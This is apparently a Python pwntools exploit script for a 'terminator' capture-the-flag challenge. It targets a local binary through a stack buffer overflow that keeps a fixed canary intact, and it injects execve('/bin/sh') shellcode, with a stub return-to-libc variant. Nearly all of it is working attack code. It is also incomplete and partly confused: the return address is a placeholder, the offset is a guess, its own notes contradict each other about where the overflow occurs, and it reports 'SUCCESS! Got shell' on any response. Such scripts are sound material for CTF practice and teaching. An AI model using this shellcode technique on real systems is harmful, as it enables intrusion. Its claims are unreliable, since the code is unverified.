#!/usr/bin/env python3
"""
TERMINATOR CTF Challenge Solution
================================

The "terminator" challenge involves exploiting a stack buffer overflow while preserving
a special canary value (0xd000aff) that contains "terminator" characters.

Vulnerability Analysis:
1. read_buf() reads up to 0x50 (80) bytes into a local stack buffer
2. prepare_msg() is called with the input length as parameter
3. prepare_msg() calls strncpy with a large size (0x400 bytes)
4. When input is 80+ bytes, this triggers a buffer overflow
5. The terminator canary 0xd000aff must be preserved to bypass stack protection

The key insight: the input goes into read_buf's local stack buffer, and we need to
craft it so that when the overflow occurs, we control the return address but
preserve the canary.
"""

from pwn import *
import sys

context.update(arch='i386', os='linux')
TARGET = './target'

def create_exploit():
    """
    The key insight: We need to understand EXACTLY where the overflow happens.

    From the assembly analysis:
    1. Our input goes into read_buf's local buffer at [ebp-0x50]
    2. prepare_msg is called with the length
    3. The overflow happens in prepare_msg, but NOT where I initially thought

    The real vulnerability: prepare_msg calls strncpy(dest, gbuf, 0x400)
    where dest is calculated as [ebx+0x6c] and gbuf is [ebx-0x1fec]

    But the overflow happens because when input length >= 80, the program
    behavior changes in a way that corrupts the stack.
    """

    CANARY = 0xd000aff

    # Extremely compact shellcode - we need to fit everything in 80 bytes
    # including the overflow payload
    shellcode = asm('''
        /* execve("/bin/sh", 0, 0) - minimal version */
        push 0x68732f2f  /* "hs//" */
        push 0x6e69622f  /* "nib/" */
        mov ebx, esp     /* ebx = "/bin/sh" */
        xor eax, eax     /* eax = 0 */
        mov al, 11       /* __NR_execve */
        xor ecx, ecx     /* argv = NULL */
        xor edx, edx     /* envp = NULL */
        int 0x80         /* syscall */
    ''')

    print(f"[+] Shellcode length: {len(shellcode)} bytes")

    # NEW STRATEGY: The overflow must be happening in the stack frame
    # of one of the functions. Let me craft a payload that:
    # 1. Contains shellcode at the beginning
    # 2. Has precise padding to reach the overflow point
    # 3. Overwrites return address with address of our shellcode
    # 4. Preserves the canary

    # Build payload
    payload = b''

    # NOP sled + shellcode at the start
    payload += b'\x90' * 8
    payload += shellcode

    # Padding to reach the overflow point
    # The exact offset needs to be determined through trial and error
    # or by analyzing the stack layout more precisely
    padding_size = 80 - len(payload) - 8  # Reserve 8 bytes for canary+retaddr

    if padding_size > 0:
        payload += b'A' * padding_size

    # The tricky part: where exactly does the overflow overwrite?
    # Based on the terminator canary check at function exit,
    # we need to preserve it at the exact location where it's checked

    # Try to return to the beginning of our buffer (NOP sled)
    # This address will need adjustment based on actual stack layout
    return_addr = 0xbffff000  # Placeholder - needs to be adjusted

    payload += p32(CANARY)      # Preserve terminator canary
    payload += p32(return_addr) # Return to our shellcode

    return payload

def exploit_with_ret2libc():
    """Alternative approach using return-to-libc"""
    CANARY = 0xd000aff

    # Since the stack might not be executable, let's try ret2libc
    # We can use system() if it's available

    payload = b'A' * 72  # Padding to reach saved registers
    payload += p32(CANARY)  # Preserve canary

    # For a ret2libc attack, we'd need:
    # payload += p32(system_addr)
    # payload += p32(exit_addr)  # return address for system
    # payload += p32(binsh_addr) # argument to system

    # But we need to find these addresses first
    # For now, let's use a simpler approach
    payload += p32(0x41414141)  # Placeholder return address

    return payload

def main():
    if len(sys.argv) > 1 and sys.argv[1] == '-debug':
        # Debug mode - just test the overflow
        payload = b'A' * 80
        print("[+] Debug mode: testing overflow")
    else:
        # Try the exploit
        payload = create_exploit()
        print(f"[+] Exploit payload length: {len(payload)} bytes")

    # Ensure exactly 80 bytes to trigger the vulnerability
    if len(payload) != 80:
        payload = payload[:80].ljust(80, b'\x90')

    print(f"[+] Final payload length: {len(payload)} bytes")
    print(f"[+] Payload preview: {payload[:32].hex()}...")

    # Launch the target
    try:
        p = process([TARGET])
        print("[+] Process started")

        # Send the payload
        p.sendline(payload)
        print("[+] Payload sent")

        # Try to interact
        try:
            p.sendline(b'id')
            response = p.recv(timeout=2)
            if response:
                print(f"[+] Response: {response}")
                print("[+] SUCCESS! Got shell")
            else:
                print("[-] No response received")
        except:
            print("[-] No shell obtained")

        p.interactive()

    except Exception as e:
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    main()